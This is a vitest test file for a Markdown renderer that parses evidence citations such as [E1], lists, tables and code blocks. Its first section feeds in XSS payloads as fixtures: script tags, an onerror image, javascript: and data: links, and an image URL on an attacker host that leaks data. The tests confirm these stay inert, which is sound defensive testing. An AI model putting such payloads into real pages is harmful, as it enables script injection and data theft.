import { describe, expect, it } from "vitest";
import { type Block, type Inline, inlineText, markdownPreview, parseInline, parseMarkdown, safeHref } from "./markdown";

function paragraph(block: Block | undefined): Inline[] {
  if (!block || block.type !== "paragraph") throw new Error(`expected a paragraph, got ${block?.type}`);
  return block.children;
}

describe("untrusted content stays text", () => {
  it("keeps raw HTML as visible text", () => {
    const [block] = parseMarkdown("Hello <script>alert(1)</script> <img src=x onerror=alert(1)>");
    expect(inlineText(paragraph(block))).toBe("Hello <script>alert(1)</script> <img src=x onerror=alert(1)>");
  });

  it("decodes the backend's escaped HTML into text, not markup", () => {
    const [block] = parseMarkdown("&lt;script>alert(1)&lt;/script> &amp;&amp; x");
    const nodes = paragraph(block);
    expect(nodes).toEqual([{ type: "text", text: "<script>alert(1)</script> && x" }]);
  });

  it("only makes http, https and mailto links clickable", () => {
    const [block] = parseMarkdown("[a](javascript:alert(1)) [b](https://example.com/x) [c](data:text/html,x) " +
      "[d](/relative) [e](mailto:dev@example.com) [f](vbscript:x) [g](JaVaScRiPt:alert(1))");
    const links = paragraph(block).filter((node) => node.type === "link");
    expect(links.map((link) => (link.type === "link" ? link.href : "?"))).toEqual(
      [null, "https://example.com/x", null, null, "mailto:dev@example.com", null, null]);
  });

  it("never loads images", () => {
    const [block] = parseMarkdown("![secret](https://attacker.example/leak?data=1)");
    expect(paragraph(block)).toEqual([{ type: "image", alt: "secret", src: "https://attacker.example/leak?data=1" }]);
  });

  it("rejects URLs with whitespace or control characters", () => {
    expect(safeHref("https://example.com/a b")).toBeNull();
    expect(safeHref("https://example.com/\u0000")).toBeNull();
    expect(safeHref("//evil.example")).toBeNull();
  });

  it("leaves code as written", () => {
    const blocks = parseMarkdown("```html\n<script>&lt;b&gt;</script>\n```\n\nUse `a <b> &amp;` here.");
    expect(blocks[0]).toEqual({ type: "code", lang: "html", text: "<script>&lt;b&gt;</script>" });
    expect(paragraph(blocks[1])).toContainEqual({ type: "code", text: "a <b> &amp;" });
  });
});

describe("citations", () => {
  it("parses single and grouped evidence ids", () => {
    const nodes = parseInline("Defined in `auth.py` [E1], called by two routes [E2, E3][E4].");
    expect(nodes.filter((node) => node.type === "citation")).toEqual([
      { type: "citation", id: "E1" }, { type: "citation", id: "E2" }, { type: "citation", id: "E3" },
      { type: "citation", id: "E4" },
    ]);
  });

  it("does not treat links or code as citations", () => {
    expect(parseInline("[E1](https://example.com)")[0]?.type).toBe("link");
    expect(parseInline("`[E1]`")).toEqual([{ type: "code", text: "[E1]" }]);
  });
});

describe("structure", () => {
  it("parses headings, emphasis and paragraphs", () => {
    const blocks = parseMarkdown("## Where\n\n**Bold** and *italic* and snake_case_name.");
    expect(blocks[0]).toMatchObject({ type: "heading", level: 2 });
    const nodes = paragraph(blocks[1]);
    expect(nodes[0]).toEqual({ type: "strong", children: [{ type: "text", text: "Bold" }] });
    expect(nodes).toContainEqual({ type: "em", children: [{ type: "text", text: "italic" }] });
    expect(inlineText(nodes)).toContain("snake_case_name");
  });

  it("parses nested and ordered lists", () => {
    const [list] = parseMarkdown("- one\n  - nested\n- two\n\n1. first\n2. second");
    expect(list).toMatchObject({ type: "list", ordered: false });
    if (list?.type !== "list") throw new Error("list expected");
    expect(list.items).toHaveLength(2);
    expect(list.items[0]?.[1]).toMatchObject({ type: "list", ordered: false });
    const blocks = parseMarkdown("1. first\n2. second");
    expect(blocks[0]).toMatchObject({ type: "list", ordered: true, start: 1 });
  });

  it("keeps a code block inside a list item", () => {
    const [list] = parseMarkdown("1. Look here:\n\n   ```python\n   def f():\n       pass\n   ```\n2. Next");
    if (list?.type !== "list") throw new Error("list expected");
    expect(list.items).toHaveLength(2);
    expect(list.items[0]?.[1]).toEqual({ type: "code", lang: "python", text: "def f():\n    pass" });
  });

  it("parses tables", () => {
    const [table] = parseMarkdown("| Symbol | File |\n|:--|--:|\n| `a` | x.py |\n| b | y\\|z |");
    expect(table).toMatchObject({ type: "table", align: ["left", "right"] });
    if (table?.type !== "table") throw new Error("table expected");
    expect(table.rows).toHaveLength(2);
    expect(inlineText(table.rows[1]?.[1] ?? [])).toBe("y|z");
  });

  it("handles block quotes, rules and hard breaks", () => {
    const blocks = parseMarkdown("> quoted\n\n---\n\nline one  \nline two");
    expect(blocks.map((block) => block.type)).toEqual(["blockquote", "hr", "paragraph"]);
    expect(paragraph(blocks[2])).toContainEqual({ type: "break" });
  });

  it("closes an unterminated code fence at the end", () => {
    expect(parseMarkdown("```\ncode")).toEqual([{ type: "code", lang: null, text: "code" }]);
  });

  it("previews Markdown as one line of text", () => {
    expect(markdownPreview("## Title\n\n`AuthService` is called by **two** routes [E1].", 40))
      .toBe("Title AuthService is called by two rout…");
  });
});
